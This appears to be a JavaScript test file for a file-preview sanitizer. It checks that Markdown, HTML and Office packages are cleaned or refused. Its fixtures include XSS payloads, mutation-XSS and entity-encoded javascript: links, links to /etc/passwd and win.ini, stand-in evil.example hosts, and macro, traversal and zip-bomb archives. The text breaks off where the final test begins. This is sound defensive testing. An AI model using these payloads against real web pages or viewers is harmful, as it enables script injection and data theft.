// Independent evidence for host/preview-format.js. Everything here is local:
// no SSH, no network, no packaging.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { lstat, mkdtemp, readFile, readdir, rm, stat, symlink, truncate, writeFile, mkdir } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { deflateRawSync } from 'node:zlib';
import { parse as parseHtml } from 'parse5';
import { fromMarkdown } from 'mdast-util-from-markdown';
import { gfmFromMarkdown } from 'mdast-util-gfm';
import { gfm } from 'micromark-extension-gfm';
import { classifyPreview, preparePreviewFile, sanitizeHtml, sanitizeMarkdown } from '../host/preview-format.js';
import { codec } from '../host/policy.js';

// Assertions read the re-parsed document, not the source text: escaped markup in
// text is inert, while a real node is not. This is what the viewer would see.
function markdownNodes(markdown) {
  return fromMarkdown(markdown, { extensions: [gfm()], mdastExtensions: [gfmFromMarkdown()] });
}

function walkMarkdown(node, visit) {
  visit(node);
  for (const child of node.children ?? []) walkMarkdown(child, visit);
}

function markdownLinks(markdown) {
  const links = [];
  walkMarkdown(markdownNodes(markdown), node => {
    if (node.type === 'link') links.push(node.url);
  });
  return links;
}

function markdownTypes(markdown) {
  const types = new Set();
  walkMarkdown(markdownNodes(markdown), node => types.add(node.type));
  return types;
}

function htmlNodes(html) {
  const nodes = [];
  const visit = node => {
    nodes.push(node);
    for (const child of node.childNodes ?? []) visit(child);
  };
  visit(parseHtml(html));
  return nodes;
}

const htmlTags = html => htmlNodes(html).map(node => String(node.tagName ?? node.nodeName).toLowerCase());
const htmlAttrs = html => htmlNodes(html)
  .flatMap(node => (node.attrs ?? []).map(item => [node.tagName, String(item.name).toLowerCase()]));

const PORT = 45877;
const MiB = 1024 * 1024;
const linked = (alias, path, port = PORT) => codec.format({ alias, path }, port);

async function workspace(t) {
  const dir = await mkdtemp(join(tmpdir(), 'dsh-preview-format-'));
  t.after(() => rm(dir, { recursive: true, force: true }));
  return dir;
}

const write = (dir, name, data) => writeFile(join(dir, name), data);
const read = (dir, name) => readFile(join(dir, name));
const sha = buffer => createHash('sha256').update(buffer).digest('hex');

async function rejects(fn, code) {
  await assert.rejects(fn, error => {
    assert.equal(error?.code, code, `expected ${code}, got ${error?.code ?? error?.message}`);
    return true;
  });
}

// ---------------------------------------------------------------------------
// Minimal ZIP writer so the OOXML fixtures are real archives, not mocks.
// ---------------------------------------------------------------------------

const CRC_TABLE = (() => {
  const table = new Int32Array(256);
  for (let index = 0; index < 256; index++) {
    let value = index;
    for (let bit = 0; bit < 8; bit++) value = value & 1 ? 0xedb88320 ^ (value >>> 1) : value >>> 1;
    table[index] = value;
  }
  return table;
})();

function crc32(buffer) {
  let value = -1;
  for (const byte of buffer) value = CRC_TABLE[(value ^ byte) & 0xff] ^ (value >>> 8);
  return (value ^ -1) >>> 0;
}

// entries: [{ name, data, method?, declaredSize? }]
function buildZip(entries) {
  const locals = [];
  const centrals = [];
  let offset = 0;
  for (const entry of entries) {
    const name = Buffer.from(entry.name, 'utf8');
    const raw = Buffer.isBuffer(entry.data) ? entry.data : Buffer.from(entry.data, 'utf8');
    const method = entry.method ?? 0;
    const body = method === 8 ? deflateRawSync(raw) : raw;
    const size = entry.declaredSize ?? raw.length;
    const crc = crc32(raw);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0, 6);
    local.writeUInt16LE(method, 8);
    local.writeUInt16LE(0, 10);
    local.writeUInt16LE(0x21, 12);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(body.length, 18);
    local.writeUInt32LE(size, 22);
    local.writeUInt16LE(name.length, 26);
    local.writeUInt16LE(0, 28);
    locals.push(local, name, body);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(0, 8);
    central.writeUInt16LE(method, 10);
    central.writeUInt16LE(0, 12);
    central.writeUInt16LE(0x21, 14);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(body.length, 20);
    central.writeUInt32LE(size, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt16LE(0, 30);
    central.writeUInt16LE(0, 32);
    central.writeUInt16LE(0, 34);
    central.writeUInt16LE(0, 36);
    central.writeUInt32LE(0, 38);
    central.writeUInt32LE(offset, 42);
    centrals.push(central, name);
    offset += local.length + name.length + body.length;
  }
  const directory = Buffer.concat(centrals);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(directory.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, directory, end]);
}

const CONTENT_TYPES = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`;

const DOCUMENT = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>`;

const ROOT_RELS = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`;

const docxEntries = (extra = []) => [
  { name: '[Content_Types].xml', data: CONTENT_TYPES },
  { name: '_rels/.rels', data: ROOT_RELS },
  { name: 'word/document.xml', data: DOCUMENT },
  ...extra,
];

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
const JPEG = Buffer.concat([
  Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]), Buffer.from('JFIF\0', 'latin1'),
  Buffer.from([0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00]), Buffer.from([0xff, 0xd9]),
]);
const GIF = Buffer.concat([Buffer.from('GIF89a', 'latin1'), Buffer.from([0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x3b])]);
const WEBP = Buffer.concat([Buffer.from('RIFF', 'latin1'), Buffer.from([0x1a, 0x00, 0x00, 0x00]), Buffer.from('WEBPVP8 ', 'latin1'), Buffer.alloc(14)]);

const PDF = Buffer.from([
  '%PDF-1.4\n',
  '1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n',
  '2 0 obj<</Type/Pages/Kids[]/Count 0>>endobj\n',
  'trailer<</Root 1 0 R>>\n',
  '%%EOF\n',
].join(''), 'latin1');

// ---------------------------------------------------------------------------
// classifyPreview
// ---------------------------------------------------------------------------

test('classifyPreview maps each family to its kind and byte cap', () => {
  const cases = [
    ['/srv/a/README.md', 'markdown', '.md', 2 * MiB],
    ['/srv/a/notes.markdown', 'markdown', '.markdown', 2 * MiB],
    ['/srv/a/page.HTML', 'html', '.html', 2 * MiB],
    ['/srv/a/main.py', 'text', '.py', 2 * MiB],
    ['/srv/a/access.log', 'text', '.log', 2 * MiB],
    ['/srv/a/photo.JPG', 'image', '.jpg', 24 * MiB],
    ['/srv/a/photo.webp', 'image', '.webp', 24 * MiB],
    ['/srv/a/paper.pdf', 'pdf', '.pdf', 24 * MiB],
    ['/srv/a/spec.docx', 'ooxml', '.docx', 24 * MiB],
    ['/srv/a/deck.pptx', 'ooxml', '.pptx', 24 * MiB],
    ['/srv/a/book.xlsx', 'ooxml', '.xlsx', 24 * MiB],
  ];
  for (const [path, kind, ext, maxBytes] of cases) {
    assert.deepEqual({ ...classifyPreview(path) }, { ext, kind, maxBytes }, path);
  }
  assert.equal(classifyPreview('/srv/.hidden.md').kind, 'markdown');
});

test('classifyPreview refuses binaries, unsupported and malformed paths', () => {
  for (const path of ['/a/x.zip', '/a/x.exe', '/a/legacy.doc', '/a/x.jar', '/a/clip.mp4', '/a/fonts.woff2', '/a/x.xlsm']) {
    assert.throws(() => classifyPreview(path), error => error.code === 'binary', path);
  }
  for (const path of ['/a/icon.svg', '/a/page.xhtml', '/a/movie.srt', '/a/noext', '/a/weird.qqq']) {
    assert.throws(() => classifyPreview(path), error => error.code === 'unsupported', path);
  }
  for (const path of ['', '/a/\u0000bad.md', 'x'.repeat(5000) + '.md', null, 42, undefined]) {
    assert.throws(() => classifyPreview(path), error => error.code === 'invalid', String(path).slice(0, 12));
  }
});

// ---------------------------------------------------------------------------
// Markdown
// ---------------------------------------------------------------------------

test('markdown drops raw HTML, images and unapproved links while keeping text', () => {
  const source = [
    '# Title',
    '',
    '<script>alert(1)</script>',
    '<img src="http://evil.example/x.png" onerror="alert(2)">',
    '<iframe src="https://evil.example/"></iframe>',
    '<style>body{background:url(http://evil.example/p)}</style>',
    '',
    'inline <span onclick="steal()">span text</span> stays',
    '',
    '![hidden](/etc/passwd)',
    '',
  ].join('\n');
  const output = sanitizeMarkdown(source, PORT);
  assert.match(output, /^# Title$/m);
  assert.match(output, /inline span text stays/);
  assert.doesNotMatch(output, /<\s*(?:script|iframe|style|img)\b/iu);
  assert.doesNotMatch(output, /onerror|onclick|alert\(/iu);
  assert.doesNotMatch(output, /!\[/u);
  assert.doesNotMatch(output, /!\[hidden\]/u);
  assert.doesNotMatch(output, /etc\/passwd/);
  assert.doesNotMatch(output, /evil\.example/u);
});

test('markdown keeps authorized remote_file_link and in-page anchors, removes all other targets', () => {
  const allowed = linked('lab', '/srv/a/report 1 中文.md');
  const source = [
    `[keep](${allowed})`,
    '[anchor](#section-2)',
    '[bad-anchor](#has space)',
    '[external](https://evil.example/x)',
    '[protocol](//evil.example/x)',
    '[script](javascript:alert(1))',
    '[data](data:text/html,<script>alert(1)</script>)',
    '[file](file:///C:/Windows/win.ini)',
    '[relative](/srv/a/secret)',
    '[wrong-port](http://127.0.0.1:9999/open#v=1&alias=lab&path=%2Fsrv%2Fa)',
    '[traversal](http://127.0.0.1:45877/open#v=1&alias=lab&path=%2Fsrv%2F..%2Fetc)',
    '',
  ].join('\n');
  const output = sanitizeMarkdown(source, PORT);
  // Exactly two link nodes may survive: the authorized one and the in-page anchor.
  const hrefs = markdownLinks(output);
  assert.equal(hrefs.length, 2, output);
  assert.equal(hrefs[1], '#section-2');
  assert.deepEqual(codec.parse(hrefs[0], PORT), { alias: 'lab', path: '/srv/a/report 1 中文.md' });
  for (const token of ['evil.example', 'javascript:', 'data:', 'file://', '/srv/a/secret', '9999', '/..']) {
    assert.ok(!output.includes(token), `still present: ${token}\n${output}`);
  }
  // Labels survive as plain text, so nothing silently disappears.
  for (const kept of ['keep', 'anchor', 'external', 'script', 'relative', 'wrong-port', 'traversal', 'bad-anchor']) {
    assert.ok(output.includes(kept), `lost label: ${kept}\n${output}`);
  }
});

test('markdown honours a non-default link port', () => {
  const source = `[a](${linked('lab', '/srv/x.md', 40000)}) [b](${linked('lab', '/srv/x.md', PORT)})`;
  const output = sanitizeMarkdown(source, 40000);
  assert.match(output, /\[a\]\(http:\/\/127\.0\.0\.1:40000\/open/);
  assert.doesNotMatch(output, /\[b\]\(/u);
});

test('markdown drops reference definitions and autolinks', () => {
  const source = [
    '[ref link][target] and <https://evil.example/auto>',
    '',
    '[target]: https://evil.example/definition',
    '',
  ].join('\n');
  const output = sanitizeMarkdown(source, PORT);
  // No link node may be minted from a reference definition or an autolink.
  assert.deepEqual(markdownLinks(output), []);
  assert.doesNotMatch(output, /\]\[/u);
  assert.doesNotMatch(output, /^\[target\]:/mu);
  assert.match(output, /ref link/u);
});

test('markdown converts mermaid fences to text and never leaves a live fence', () => {
  const source = '```mermaid\ngraph TD; A-->B\n```\n\n```js\nconst a = 1 < 2;\n```\n';
  const output = sanitizeMarkdown(source, PORT);
  assert.match(output, /^```text$/mu);
  assert.doesNotMatch(output, /mermaid/u);
  assert.match(output, /const a = 1 < 2;/u);
  assert.match(output, /^```js$/mu);
});

test('markdown keeps GFM structure intact and is idempotent', () => {
  const source = [
    '# H1', '', '## H2', '',
    '**bold** *em* ~~strike~~ `code`', '',
    '> quote', '',
    '- [x] done', '- [ ] todo', '',
    '1. one', '2. two', '',
    '| a | b |', '| - | - |', '| 1 | 2 |', '',
    '```', 'plain', '```', '',
    '---', '',
  ].join('\n');
  const once = sanitizeMarkdown(source, PORT);
  for (const fragment of ['# H1', '## H2', '**bold**', '*em*', '~~strike~~', '`code`', '> quote',
    '- [x] done', '- [ ] todo', '1. one', '| a | b |', '| - | - |', '| 1 | 2 |', '```', '---']) {
    assert.ok(once.includes(fragment), `missing ${fragment}\n${once}`);
  }
  assert.equal(sanitizeMarkdown(once, PORT), once);
});

test('markdown cannot smuggle markup through escapes, entities or broken backticks', () => {
  const source = [
    '&lt;script&gt;alert(1)&lt;/script&gt;',
    '',
    '`unclosed backtick <script>alert(1)</script>',
    '',
    'text </script><img src=x onerror=alert(1)> tail',
    '',
    '`` `` ` <iframe src=//evil> `` `` ``',
    '',
  ].join('\n');
  const output = sanitizeMarkdown(source, PORT);
  // Assert on the parsed tree: escaped text is inert, an `html` node is not.
  const types = markdownTypes(output);
  for (const forbidden of ['html', 'image', 'definition', 'link', 'linkReference']) {
    assert.ok(!types.has(forbidden), `${forbidden} node survived:\n${output}`);
  }
  assert.doesNotMatch(output, /onerror/iu);
  // Unicode bidi overrides must not survive into the viewer either.
  assert.doesNotMatch(sanitizeMarkdown('a\u202eb\u202cc', PORT), /[\u202a-\u202e\u2066-\u2069]/u);
});

test('frontmatter is never handed to the viewer as a directive', () => {
  const source = '---\ntitle: pwn\nbanner: <script>alert(1)</script>\n---\n\n# Body\n';
  const output = sanitizeMarkdown(source, PORT);
  assert.match(output, /# Body/u);
  assert.doesNotMatch(output, /<script/iu);
  assert.doesNotMatch(output, /banner:/u);
});

// ---------------------------------------------------------------------------
// HTML
// ---------------------------------------------------------------------------

const cspOf = html => /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/u.exec(html)?.[1] ?? '';

test('html rebuild is passive: no scripts, handlers, frames, forms, base or external refs', () => {
  const source = `<!doctype html><html><head><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/a.css">
<meta http-equiv="refresh" content="0;url=https://evil.example/"><style>@import url(https://evil.example/s.css);</style></head>
<body onload="alert(1)"><h1 id="t" onclick="alert(2)">Hi</h1>
<script>alert(3)</script><script src="https://evil.example/x.js"></script>
<iframe src="https://evil.example/i"></iframe><object data="https://evil.example/o"></object>
<embed src="https://evil.example/e"><svg><script>alert(4)</script></svg>
<form action="https://evil.example/post"><input name="a"><button>b</button></form>
<img src="https://evil.example/p.png" alt="diagram">
<a href="https://evil.example/out">external</a><a href="javascript:alert(5)">js</a>
<p style="background:url(https://evil.example/bg)">styled</p>
<template><script>alert(6)</script></template></body></html>`;
  const output = sanitizeHtml(source, PORT);
  assert.match(output, /^<!doctype html>/u);
  for (const pattern of [/<\s*script/iu, /<\s*iframe/iu, /<object/iu, /<embed/iu, /<\s*svg/iu, /<form/iu,
    /<input/iu, /<button/iu, /<base/iu, /<link/iu, /onload/iu, /onclick/iu, /javascript:/iu, /evil\.example/iu,
    /http-equiv="refresh"/iu, /@import/iu, /url\(/iu]) {
    assert.doesNotMatch(output, pattern, String(pattern));
  }
  assert.match(output, /<h1 id="t">Hi<\/h1>/u);
  assert.match(output, /\[diagram\]/u);
  assert.match(output, /external/u);
  assert.match(output, /js/u);
  const csp = cspOf(output);
  for (const directive of ["default-src 'none'", "script-src 'none'", "img-src 'none'", "connect-src 'none'",
    "form-action 'none'", "base-uri 'none'", "object-src 'none'", "frame-src 'none'"]) {
    assert.ok(csp.includes(directive), `csp missing ${directive}: ${csp}`);
  }
  // The only stylesheet is our own inline one, and it references nothing remote.
  const styles = [...output.matchAll(/<style>([\s\S]*?)<\/style>/gu)].map(match => match[1]);
  assert.ok(styles.length >= 1);
  for (const style of styles) assert.doesNotMatch(style, /url\(|@import|expression\(/iu);
});

test('html keeps only the authorized link, adding target and rel', () => {
  const allowed = linked('lab', '/srv/a/paper.pdf');
  const source = `<p><a href="${allowed}">open</a><a href="https://evil.example/">bad</a><a href="#frag">frag</a><a href="data:text/html,x">data</a></p>`;
  const output = sanitizeHtml(source, PORT);
  const anchors = [...output.matchAll(/<a\b[^>]*>/gu)].map(match => match[0]);
  assert.equal(anchors.length, 2, output);
  assert.match(anchors[0], /target="_blank"/u);
  assert.match(anchors[0], /rel="noopener noreferrer"/u);
  const href = /href="([^"]+)"/u.exec(anchors[0])[1].replaceAll('&amp;', '&');
  assert.deepEqual(codec.parse(href, PORT), { alias: 'lab', path: '/srv/a/paper.pdf' });
  assert.match(anchors[1], /href="#frag"/u);
  assert.doesNotMatch(output, /evil\.example|data:text/iu);
});

test('html survives parser-mutation and encoding tricks', () => {
  const payloads = [
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<p><!--<script>alert(1)</script>--></p>',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<a href="javascript&#58;alert(1)">ent</a>',
    '<a href="&#106;avascript:alert(1)">ent2</a>',
    '<p title="&quot;><script>alert(1)</script>">t</p>',
    '<svg></svg><script>alert(1)</script>',
    '<p>a</p><script>alert("</p><p>")</script>',
  ];
  for (const payload of payloads) {
    const output = sanitizeHtml(payload, PORT);
    const tags = htmlTags(output);
    for (const forbidden of ['script', 'img', 'svg', 'math', 'iframe', 'template']) {
      assert.ok(!tags.includes(forbidden), `${forbidden} survived: ${payload}`);
    }
    for (const [tag, name] of htmlAttrs(output)) {
      assert.ok(!name.startsWith('on'), `${name} on ${tag}: ${payload}`);
      assert.ok(!['src', 'srcset', 'style', 'formaction', 'action'].includes(name), `${name}: ${payload}`);
    }
    assert.ok(!/javascript:|vbscript:/iu.test(output), payload);
    assert.match(output, /^<!doctype html>/u);
    // A second pass must be a fixed point: nothing re-appears after re-parsing.
    assert.equal(sanitizeHtml(output, PORT), output);
  }
});

test('html structure survives a rebuild and stays idempotent', () => {
  const source = '<body><h2 id="s">Section</h2><p>text <strong>bold</strong></p><ul><li>a</li><li>b</li></ul>' +
    '<table><tr><th>k</th></tr><tr><td>v</td></tr></table><pre><code class="language-js">a &lt; b</code></pre>' +
    '<blockquote><p>q</p></blockquote></body>';
  const once = sanitizeHtml(source, PORT);
  assert.match(once, /<h2 id="s">Section<\/h2>/u);
  assert.match(once, /<strong>bold<\/strong>/u);
  assert.match(once, /<li>a<\/li>/u);
  assert.match(once, /<th>k<\/th>/u);
  assert.match(once, /language-js/u);
  assert.match(once, /a &lt; b/u);
  assert.match(once, /<blockquote>/u);
  assert.equal(sanitizeHtml(once, PORT), once);
});

// ---------------------------------------------------------------------------
// Text, images, PDF
// ---------------------------------------------------------------------------

test('text previews must be UTF-8 without NUL and are left byte-identical', async t => {
  const dir = await workspace(t);
  const good = Buffer.from('plain text 中文\nsecond line\n', 'utf8');
  await write(dir, 'notes.txt', good);
  await preparePreviewFile(join(dir, 'notes.txt'), classifyPreview('/x/notes.txt'), PORT);
  assert.equal(sha(await read(dir, 'notes.txt')), sha(good));

  await write(dir, 'broken.txt', Buffer.from([0x61, 0xff, 0xfe, 0x62]));
  await rejects(() => preparePreviewFile(join(dir, 'broken.txt'), classifyPreview('/x/broken.txt'), PORT), 'binary');

  await write(dir, 'nul.txt', 'a\u0000b');
  await rejects(() => preparePreviewFile(join(dir, 'nul.txt'), classifyPreview('/x/nul.txt'), PORT), 'binary');

  await write(dir, 'utf16.txt', Buffer.from('\ufeffhello', 'utf16le'));
  await rejects(() => preparePreviewFile(join(dir, 'utf16.txt'), classifyPreview('/x/utf16.txt'), PORT), 'binary');
});

test('text over 2 MiB is refused before and after processing', async t => {
  const dir = await workspace(t);
  await write(dir, 'big.txt', Buffer.alloc(2 * MiB + 1, 0x61));
  await rejects(() => preparePreviewFile(join(dir, 'big.txt'), classifyPreview('/x/big.txt'), PORT), 'too_large');
});

test('images need a real signature; PDFs need header and %%EOF', async t => {
  const dir = await workspace(t);
  const images = [['a.png', PNG], ['b.JPG', JPEG], ['c.jpeg', JPEG], ['d.gif', GIF], ['e.webp', WEBP]];
  for (const [name, bytes] of images) {
    await write(dir, name, bytes);
    const hash = sha(bytes);
    await preparePreviewFile(join(dir, name), classifyPreview('/x/' + name), PORT);
    assert.equal(sha(await read(dir, name)), hash, name);
  }
  await write(dir, 'fake.png', Buffer.from('GIF89a....', 'latin1'));
  await rejects(() => preparePreviewFile(join(dir, 'fake.png'), classifyPreview('/x/fake.png'), PORT), 'binary');

  await write(dir, 'paper.pdf', PDF);
  await preparePreviewFile(join(dir, 'paper.pdf'), classifyPreview('/x/paper.pdf'), PORT);
  assert.equal(sha(await read(dir, 'paper.pdf')), sha(PDF));

  await write(dir, 'app.pdf', Buffer.concat([Buffer.from('MZ', 'latin1'), Buffer.alloc(64)]));
  await rejects(() => preparePreviewFile(join(dir, 'app.pdf'), classifyPreview('/x/app.pdf'), PORT), 'binary');

  await write(dir, 'cut.pdf', Buffer.from('%PDF-1.7\n1 0 obj\n', 'latin1'));
  await rejects(() => preparePreviewFile(join(dir, 'cut.pdf'), classifyPreview('/x/cut.pdf'), PORT), 'binary');

  await write(dir, 'html.pdf', Buffer.from('<html>not a pdf</html>', 'utf8'));
  await rejects(() => preparePreviewFile(join(dir, 'html.pdf'), classifyPreview('/x/html.pdf'), PORT), 'binary');
});

test('a document over 24 MiB is refused', async t => {
  const dir = await workspace(t);
  await write(dir, 'huge.pdf', '');
  await truncate(join(dir, 'huge.pdf'), 24 * MiB + 1);
  await rejects(() => preparePreviewFile(join(dir, 'huge.pdf'), classifyPreview('/x/huge.pdf'), PORT), 'too_large');
});

// ---------------------------------------------------------------------------
// OOXML
// ---------------------------------------------------------------------------

const ooxml = async (dir, name, entries) => {
  const buffer = buildZip(entries);
  await write(dir, name, buffer);
  return join(dir, name);
};

test('a real minimal .docx passes untouched', async t => {
  const dir = await workspace(t);
  const file = await ooxml(dir, 'ok.docx', docxEntries());
  const before = sha(await read(dir, 'ok.docx'));
  await preparePreviewFile(file, classifyPreview('/x/ok.docx'), PORT);
  assert.equal(sha(await read(dir, 'ok.docx')), before);
});

test('realistic .docx, .pptx and .xlsx packages are accepted unchanged', async t => {
  const dir = await workspace(t);
  const part = (main, type, xml) => {
    const types = CONTENT_TYPES
      .replace('/word/document.xml', '/' + main)
      .replace('wordprocessingml.document.main+xml', type);
    const rels = ROOT_RELS.replace('word/document.xml', main);
    return [
      { name: '[Content_Types].xml', data: types },
      { name: '_rels/.rels', data: rels },
      { name: main, data: xml },
      { name: 'docProps/core.xml', data: '<?xml version="1.0"?><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"/>' },
      { name: 'docProps/app.xml', data: '<?xml version="1.0"?><Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties"/>' },
    ];
  };
  const cases = [
    ['ok.docx', part('word/document.xml', 'wordprocessingml.document.main+xml', DOCUMENT)],
    ['ok.pptx', part('ppt/presentation.xml', 'presentationml.presentation.main+xml',
      '<?xml version="1.0"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main"><p:sldIdLst/></p:presentation>')],
    ['ok.xlsx', part('xl/workbook.xml', 'spreadsheetml.sheet.main+xml',
      '<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets/></workbook>')],
  ];
  for (const [name, entries] of cases) {
    const file = await ooxml(dir, name, entries);
    const before = sha(await read(dir, name));
    await preparePreviewFile(file, classifyPreview('/srv/' + name), PORT);
    assert.equal(sha(await read(dir, name)), before, name);
  }
});

test('a .pptx whose main part is a word document is refused', async t => {
  const dir = await workspace(t);
  const entries = docxEntries().filter(entry => entry.name !== '[Content_Types].xml');
  const file = await ooxml(dir, 'fake.pptx', [
    ...entries,
    {
      name: '[Content_Types].xml',
      data: CONTENT_TYPES.replace('/word/document.xml', '/ppt/presentation.xml')
        .replace('wordprocessingml.document.main+xml', 'presentationml.presentation.main+xml'),
    },
    { name: 'ppt/presentation.xml', data: DOCUMENT },
  ]);
  await rejects(() => preparePreviewFile(file, classifyPreview('/x/fake.pptx'), PORT), 'invalid');
});

test('fake Office files are refused: OLE, plain zip, missing main part, wrong content type', async t => {
  const dir = await workspace(t);
  const ole = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(512)]);
  await write(dir, 'ole.docx', ole);
  await rejects(() => preparePreviewFile(join(dir, 'ole.docx'), classifyPreview('/x/ole.docx'), PORT), 'binary');

  await write(dir, 'plain.docx', buildZip([{ name: 'hello.txt', data: 'hi' }]));
  await rejects(() => preparePreviewFile(join(dir, 'plain.docx'), classifyPreview('/x/plain.docx'), PORT), 'invalid');

  const noMain = docxEntries().filter(entry => entry.name !== 'word/document.xml');
  await write(dir, 'nomain.docx', buildZip(noMain));
  await rejects(() => preparePreviewFile(join(dir, 'nomain.docx'), classifyPreview('/x/nomain.docx'), PORT), 'invalid');

  await write(dir, 'wrongtype.docx', buildZip([
    { name: '[Content_Types].xml', data: CONTENT_TYPES.replace('wordprocessingml.document.main+xml', 'presentationml.presentation.main+xml') },
    { name: '_rels/.rels', data: ROOT_RELS },
    { name: 'word/document.xml', data: DOCUMENT },
  ]));
  await rejects(() => preparePreviewFile(join(dir, 'wrongtype.docx'), classifyPreview('/x/wrongtype.docx'), PORT), 'invalid');

  await write(dir, 'wrongroot.docx', buildZip([
    { name: '[Content_Types].xml', data: CONTENT_TYPES },
    { name: '_rels/.rels', data: ROOT_RELS },
    { name: 'word/document.xml', data: '<?xml version="1.0"?><w:notdocument xmlns:w="http://x"/>' },
  ]));
  await rejects(() => preparePreviewFile(join(dir, 'wrongroot.docx'), classifyPreview('/x/wrongroot.docx'), PORT), 'invalid');
});

test('Office packages with macros, OLE payloads or external relationships are refused', async t => {
  const dir = await workspace(t);
  const macro = await ooxml(dir, 'macro.docx', docxEntries([{ name: 'word/vbaProject.bin', data: Buffer.alloc(32) }]));
  await rejects(() => preparePreviewFile(macro, classifyPreview('/x/macro.docx'), PORT), 'unsupported');

  const ole = await ooxml(dir, 'embedded.docx', docxEntries([{
    name: 'word/embeddings/oleObject1.bin',
    data: Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(32)]),
  }]));
  await rejects(() => preparePreviewFile(ole, classifyPreview('/x/embedded.docx'), PORT), 'unsupported');

  const rels = `<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://evil.example/x" TargetMode="External"/></Relationships>`;
  const external = await ooxml(dir, 'external.docx', docxEntries([{ name: 'word/_rels/document.xml.rels', data: rels }]));
  await rejects(() => preparePreviewFile(external, classifyPreview('/x/external.docx'), PORT), 'unsupported');

  const injected = await ooxml(dir, 'activex.docx', docxEntries([{ name: 'word/activeX/activeX1.xml', data: '<x/>' }]));
  await rejects(() => preparePreviewFile(injected, classifyPreview('/x/activex.docx'), PORT), 'unsupported');
});

test('Office packages refuse DTD/entities, traversal names, duplicates and oversize entries', async t => {
  const dir = await workspace(t);
  const dtd = buildZip([
    { name: '[Content_Types].xml', data: CONTENT_TYPES.replace('<Types ', '<!DOCTYPE Types [<!ENTITY x "y">]><Types ') },
    { name: '_rels/.rels', data: ROOT_RELS },
    { name: 'word/document.xml', data: DOCUMENT },
  ]);
  await write(dir, 'dtd.docx', dtd);
  await rejects(() => preparePreviewFile(join(dir, 'dtd.docx'), classifyPreview('/x/dtd.docx'), PORT), 'invalid');

  const traversal = buildZip([...docxEntries(), { name: '../evil.xml', data: '<x/>' }]);
  await write(dir, 'trav.docx', traversal);
  await rejects(() => preparePreviewFile(join(dir, 'trav.docx'), classifyPreview('/x/trav.docx'), PORT), 'invalid');

  const backslash = buildZip([...docxEntries(), { name: 'word\\evil.xml', data: '<x/>' }]);
  await write(dir, 'slash.docx', backslash);
  await rejects(() => preparePreviewFile(join(dir, 'slash.docx'), classifyPreview('/x/slash.docx'), PORT), 'invalid');

  const duplicate = buildZip([...docxEntries(), { name: 'word/document.xml', data: DOCUMENT }]);
  await write(dir, 'dup.docx', duplicate);
  await rejects(() => preparePreviewFile(join(dir, 'dup.docx'), classifyPreview('/x/dup.docx'), PORT), 'invalid');

  const bomb = buildZip([...docxEntries(), {
    name: 'word/media/big.bin', data: 'tiny', method: 8, declaredSize: 30 * MiB,
  }]);
  await write(dir, 'bomb.docx', bomb);
  await rejects(() => preparePreviewFile(join(dir, 'bomb.docx'), classifyPreview('/x/bomb.docx'), PORT), 'too_large');

  const many = buildZip([
    ...docxEntries(),
    ...Array.from({ length: 100 }, (_, index) => ({
      name: `word/entry-${index}.bin`, data: 'x', method: 8, declaredSize: MiB,
    })),
  ]);
  await write(dir, 'total.docx', many);
  await rejects(() => preparePreviewFile(join(dir, 'total.docx'), classifyPreview('/x/total.docx'), PORT), 'too_large');
});

// ---------------------------------------------------------------------------
// preparePreviewFile plumbing
// ---------------------------------------------------------------------------

test('preparePreviewFile rewrites Markdown and HTML in place, atomically, under the byte cap', async t => {
